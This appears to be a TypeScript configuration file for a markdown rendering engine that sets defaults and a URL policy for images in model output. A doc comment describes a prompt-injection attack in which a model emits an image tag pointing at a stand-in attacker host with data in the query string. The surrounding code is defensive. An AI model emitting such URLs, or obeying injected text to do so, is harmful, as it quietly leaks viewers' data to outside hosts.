/**
 * Engine configuration and defaults.
 *
 * @module @spatial-markdown/engine
 */

import type { ThemeConfig } from './types/theme';
import { defaultTheme } from './types/theme';
import type { MeasurementContext } from './engine/measurement/measurement-context';

/**
 * Decides which image URL (if any) the renderer may load for an `<Image>`.
 * Return the URL to load (possibly rewritten, e.g. through your own image
 * proxy) or `null` to drop the image.
 */
export type ImageSrcResolver = (src: string) => string | null;

/** Default image policy: web and inline-image URLs only. */
export const defaultImageSrcResolver: ImageSrcResolver = (src) => {
  const trimmed = src.trim();
  if (trimmed.length === 0) return null;
  if (/^data:image\//i.test(trimmed)) return trimmed;
  const scheme = /^([a-z][a-z0-9+.-]*):/i.exec(trimmed);
  if (scheme === null) return trimmed; // relative URL
  const name = scheme[1]!.toLowerCase();
  return name === 'https' || name === 'http' ? trimmed : null;
};

export interface EngineConfig {
  readonly theme: ThemeConfig;
  readonly measurementCacheSize: number;
  readonly streamBufferCapacity: number;
  readonly backpressureHighWatermark: number;
  readonly backpressureLowWatermark: number;
  readonly textBatchDebounceMs: number;
  /**
   * Host-provided text measurement context. When omitted, the engine
   * auto-detects the best available backend (OffscreenCanvas in browser,
   * node-canvas in Node tests). Pass an explicit context when running
   * on QuickJS, Hermes, or other non-browser JS engines.
   */
  readonly measurementContext?: MeasurementContext;
  /**
   * Image URL policy. Image URLs come straight from model output, so a
   * prompt-injected `<Image src="https://attacker/?data=...">` would make
   * the viewer's device send a request. The default allows only `https:`,
   * `http:` and `data:image/...` URLs (plus relative URLs); supply your own
   * resolver to restrict hosts or route images through a proxy.
   */
  readonly resolveImageSrc: ImageSrcResolver;
}

export const defaultConfig: EngineConfig = {
  theme: defaultTheme,
  measurementCacheSize: 2048,
  streamBufferCapacity: 1024,
  backpressureHighWatermark: 0.75,
  backpressureLowWatermark: 0.25,
  textBatchDebounceMs: 8,
  resolveImageSrc: defaultImageSrcResolver,
};

export function mergeConfig(partial: Partial<EngineConfig>): EngineConfig {
  return { ...defaultConfig, ...partial };
}
